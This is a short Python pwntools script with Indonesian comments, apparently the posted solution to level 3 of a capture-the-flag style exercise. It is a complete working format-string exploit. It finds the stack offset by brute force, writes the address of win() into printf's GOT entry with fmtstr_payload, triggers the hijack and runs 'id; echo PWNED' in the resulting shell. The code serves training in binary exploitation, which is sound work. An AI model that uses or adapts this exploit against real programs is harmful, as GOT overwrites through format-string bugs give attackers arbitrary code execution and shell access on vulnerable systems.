#!/usr/bin/env python3
# SOLUSI LEVEL 3 — coba sendiri dulu!
# Konsep: fmtstr write ke printf@got -> win(). printf berikutnya = win().
from pwn import *
context.log_level = 'warn'
exe = ELF('./level3', checksec=False)

def find_offset():
    for i in range(1, 20):
        p = process('./level3')
        p.recvuntil(b'> ')
        p.sendline(f'AAAAAAAA.%{i}$p'.encode())
        r = p.recvuntil(b'> ')
        p.close()
        if b'0x4141414141414141' in r:
            return i
    raise Exception('offset gak ketemu')

off = find_offset()
log.success(f'offset = {off}')

p = process('./level3')
p.recvuntil(b'> ')
# tulis alamat win() ke entry GOT printf
p.sendline(fmtstr_payload(off, {exe.got['printf']: exe.sym['win']}))
p.recvuntil(b'> ')
p.sendline(b'trigger')      # printf(buf) sekarang -> win()
p.recvuntil(b'shell:')
p.sendline(b'id; echo PWNED')
print(p.recvall(timeout=2).decode(errors='ignore'))
